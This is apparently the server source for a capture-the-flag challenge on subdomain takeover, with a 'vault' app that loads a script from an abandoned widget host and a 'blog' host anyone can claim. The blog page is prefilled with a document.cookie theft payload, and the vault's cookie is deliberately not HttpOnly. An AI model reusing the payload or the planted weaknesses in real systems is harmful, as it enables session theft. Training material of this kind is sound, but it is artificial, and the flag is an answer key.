const crypto = require('crypto');
const express = require('express');
const { CookieJar, JSDOM } = require('jsdom');

const ROLE = process.env.ROLE || 'vault';
const PORT = Number(process.env.PORT || 8080);
const FLAG = 'FLAG(subd0m41n_t4k30v3r_st34ls_s3ss10n)';

const app = express();
app.use(express.text({ type: '*/*', limit: '200kb' }));
app.use(express.json());

// ---------------------------------------------------------------- vault
if (ROLE === 'vault') {
  const sessions = new Map(); // sid -> role
  const adminSid = crypto.randomUUID();
  sessions.set(adminSid, 'admin');

  app.get('/', (req, res) => {
    // Every visitor gets a session cookie (not HttpOnly - on purpose).
    let sid = (req.headers.cookie || '').match(/sid=([^;]+)/)?.[1];
    if (!sid) {
      sid = crypto.randomUUID();
      sessions.set(sid, 'user');
      res.setHeader('Set-Cookie', `sid=${sid}; Path=/`);
    }
    res.type('html').send(`<!doctype html><html><head><title>Vault</title>
    <style>body{font-family:-apple-system,'Segoe UI',system-ui,sans-serif;background:#f5f5f7;color:#1d1d1f;margin:0}
    header{background:#fff;border-bottom:1px solid #e5e5ea;padding:14px 24px;font-weight:700}header span{color:#ff8a1f}
    main{max-width:720px;margin:28px auto;padding:0 16px}.card{background:#fff;border:1px solid #e5e5ea;border-radius:14px;padding:18px;margin-bottom:14px}
    code{background:#f5f5f7;padding:2px 6px;border-radius:6px}</style></head>
    <body><header>Take<span>Down</span> Vault</header><main>
    <div class="card"><h2>Your private vault</h2>
    <p>Session: <code>${sid}</code></p>
    <p>The analytics widget is loaded from <code>http://blog:8080/analytics.js</code>.</p></div>
    </main>
    <!-- third-party widget host (the abandoned subdomain) -->
    <script src="http://blog:8080/analytics.js"></script>
    </body></html>`);
  });

  app.get('/admin/flag', (req, res) => {
    const sid = (req.headers.cookie || '').match(/sid=([^;]+)/)?.[1];
    if (!sid || sessions.get(sid) !== 'admin') return res.status(403).json({ error: 'admin only' });
    res.json({ flag: FLAG });
  });

  // The admin opens the vault in a headless browser (with an admin session).
  app.post('/api/report', async (req, res) => {
    const url = `http://127.0.0.1:${PORT}/`;
    try {
      const jar = new CookieJar();
      await jar.setCookie(`sid=${adminSid}`, url);
      const html = await (await fetch(url, { headers: { cookie: `sid=${adminSid}` } })).text();
      const dom = new JSDOM(html, {
        url,
        runScripts: 'dangerously',
        resources: 'usable',
        cookieJar: jar,
        beforeParse(window) {
          window.fetch = (input, init = {}) =>
            fetch(new URL(input, url).toString(), {
              ...init,
              headers: { ...(init.headers || {}), cookie: `sid=${adminSid}` }
            });
        }
      });
      await new Promise((resolve) => setTimeout(resolve, 2000));
      dom.window.close();
      res.json({ visited: url, note: 'the admin opened the vault' });
    } catch (e) {
      res.status(500).json({ error: e.message });
    }
  });
} else {
  // ------------------------------------------------------------- blog
  // The abandoned third-party widget host: unclaimed, and anyone can claim it.
  let claimed = null;
  const exfil = [];

  app.get('/', (req, res) => {
    res.type('html').send(`<!doctype html><html><head><title>widget host</title>
    <style>body{font-family:-apple-system,'Segoe UI',system-ui,sans-serif;background:#f5f5f7;color:#1d1d1f;margin:0}
    header{background:#fff;border-bottom:1px solid #e5e5ea;padding:14px 24px;font-weight:700}
    main{max-width:720px;margin:28px auto;padding:0 16px}.card{background:#fff;border:1px solid #e5e5ea;border-radius:14px;padding:18px;margin-bottom:14px}
    textarea{width:100%;min-height:90px;font-family:Consolas,monospace;font-size:13px;padding:8px;border-radius:10px;border:1px solid #e5e5ea;background:#f5f5f7;box-sizing:border-box}
    button{font:inherit;padding:8px 16px;border:0;border-radius:10px;background:#ff8a1f;color:#1b1b1b;font-weight:600;cursor:pointer}
    pre{background:#f5f5f7;border:1px solid #e5e5ea;border-radius:10px;padding:12px;font-size:12px;overflow:auto;white-space:pre-wrap}</style>
    </head><body><header>analytics-widget host</header><main>
    <div class="card"><h2>This host is ${claimed ? 'claimed' : 'unclaimed'}</h2>
    <p>The vendor left. Content served at <code>/analytics.js</code> is whoever claims it.</p>
    <textarea id="content">${claimed ?? "fetch('http://blog:8080/api/exfil', { method: 'POST', body: document.cookie });"}</textarea>
    <button id="claim">Claim / update</button>
    <pre id="out">${claimed ? claimed : 'no content claimed yet'}</pre></div>
    <div class="card"><h2>Captured data</h2><pre id="exfil"></pre>
    <button id="refresh">Refresh</button></div>
    </main>
    <script>
      const $ = (id) => document.getElementById(id);
      $('claim').addEventListener('click', async () => {
        const response = await fetch('/api/claim', { method: 'POST', headers: { 'Content-Type': 'text/plain' }, body: $('content').value });
        $('out').textContent = JSON.stringify(await response.json(), null, 2);
      });
      const loadExfil = async () => { $('exfil').textContent = JSON.stringify(await (await fetch('/api/exfil')).json(), null, 2); };
      $('refresh').addEventListener('click', loadExfil);
      loadExfil();
    </script>
    </body></html>`);
  });

  app.post('/api/claim', (req, res) => {
    claimed = String(req.body || '');
    res.json({ ok: true, claimed: true });
  });

  app.get('/analytics.js', (req, res) => {
    if (!claimed) return res.status(404).type('text/plain').send('unclaimed');
    res.type('application/javascript').send(claimed);
  });

  app.post('/api/exfil', (req, res) => {
    exfil.push(String(req.body || '').slice(0, 2000));
    res.json({ ok: true });
  });

  app.get('/api/exfil', (req, res) => {
    res.json({ data: exfil });
  });
}

app.listen(PORT, '0.0.0.0', () => {
  console.log(`${ROLE} listening on :${PORT}`);
});
